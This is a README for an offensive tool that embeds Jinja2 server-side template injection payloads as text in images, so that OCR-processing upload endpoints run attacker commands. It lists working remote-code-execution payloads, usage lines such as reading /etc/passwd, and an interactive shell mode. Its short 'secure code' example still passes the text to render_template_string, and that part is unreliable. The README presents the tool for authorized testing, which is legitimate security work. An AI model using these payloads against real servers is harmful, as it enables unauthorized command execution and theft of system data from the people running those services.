# SSTI OCR Exploit

Exploits Server-Side Template Injection (SSTI) vulnerabilities in Jinja2 applications that process user-uploaded images with OCR (Optical Character Recognition).

## Overview

Many web applications use OCR to extract text from images. If the extracted text is rendered using Jinja2 templates without proper sanitization, an attacker can inject template expressions that execute arbitrary code.

This tool automates the exploitation by:
1. Generating an image with SSTI payload embedded as text
2. Uploading the image via multipart POST
3. OCR extracts the payload
4. Jinja2 renders it → Remote Code Execution

## Prerequisites

```bash
pip install requests pillow
```

## Usage

### Basic Command Execution
```bash
python3 ssti.py -u http://target.com/scanner --command "id"
python3 ssti.py -u http://target.com/scanner --command "cat /etc/passwd"
python3 ssti.py -u http://target.com/scanner --command "whoami"
```

### Raw SSTI Payload (Testing/Exploration)
```bash
python3 ssti.py -u http://target.com/scanner --raw "{{ 7*7 }}"
python3 ssti.py -u http://target.com/scanner --raw "{{ config }}"
```

### Interactive Shell Mode
```bash
python3 ssti.py -u http://target.com/scanner --interactive
```

Then type commands at the `Sending>` prompt:
```
Sending> id
root
Sending> ls -la /
Sending> exit
```

## Options

| Option | Description | Example |
|--------|-------------|---------|
| `-u, --url` | Target scanner endpoint (required) | `http://target.com/upload` |
| `-o, --output` | Output image filename (default: exploit.jpg) | `-o payload.jpg` |
| `--command` | Execute system command | `--command "cat /etc/passwd"` |
| `--raw` | Send raw SSTI payload | `--raw "{{ 7*7 }}"` |
| `--interactive` | Interactive shell mode | `--interactive` |

## How SSTI via OCR Works

```
User uploads image → OCR extracts text → Template rendered
                                              ↓
                                    {{ payload }} executed
                                              ↓
                                        RCE achieved
```

### Example Vulnerable Code
```python
@app.route('/scanner', methods=['POST'])
def scanner():
    image = request.files['file']
    text = ocr_extract(image)  # Extracts "{{ url_for.__globals__['os'].popen('id').read() }}"
    return render_template_string(text)  # ❌ VULNERABLE
```

## Payloads

### Working SSTI Expressions (Jinja2)

| Payload | Purpose |
|---------|---------|
| `{{ 7*7 }}` | Test SSTI (should return 49) |
| `{{ config }}` | Dump Flask config |
| `{{ url_for.__globals__['os'].popen('id').read() }}` | Execute command |
| `{{ cycler.__init__.__globals__.os.popen('id').read() }}` | Alternative RCE vector |

### Building Custom Payloads

The tool uses this template by default:
```python
{{url_for.__globals__['os'].popen('COMMAND').read()}}
```

This works because:
- `url_for` is a Flask function always available in Jinja2 context
- `__globals__` contains module-level variables including imported modules
- `os` module is accessible → can execute commands

## Limitations

- **OCR character recognition**: Special characters (`{}[]'`) may not be extracted correctly
- **Length constraints**: Very long payloads may be truncated by OCR
- **Image quality**: Low-quality images = poor OCR extraction
- **Response encoding**: HTML entities may need decoding (handled automatically)

## Detection & Mitigation

### For Defenders
1. **Sanitize OCR output** before rendering as templates
2. **Use sandboxed Jinja2** with restricted globals
3. **Never use `render_template_string()`** with user input
4. **Validate file uploads** (check MIME types, file signatures)
5. **Run Flask with `DEBUG=False`**

### Example Secure Code
```python
from jinja2 import sandbox

@app.route('/scanner', methods=['POST'])
def scanner():
    image = request.files['file']
    text = ocr_extract(image)
    # Sanitize text
    text = escape(text)  # or use sandboxed environment
    return render_template_string(text)
```

## Troubleshooting

### "Error occured while processing the image"
- OCR couldn't extract the payload correctly
- Try simpler characters: `{{ config }}` instead of complex expressions
- Increase image quality/size

### Empty response
- OCR extracted nothing
- Check image format (PNG, JPG preferred)
- Verify target is processing images

### "Operation not permitted"
- File permissions issue
- Check image write permissions in script directory

## References

- [Jinja2 Template Injection](https://werkzeug.palletsprojects.com/en/2.0.x/)
- [OWASP SSTI](https://owasp.org/www-community/Server-Side_Template_Injection)
- [PortSwigger SSTI Guide](https://portswigger.net/research/server-side-template-injection)

## License

MIT License - Use for authorized security testing only.

## Disclaimer

This tool is for authorized security testing and educational purposes only. Unauthorized access to computer systems is illegal. The author assumes no liability for misuse.
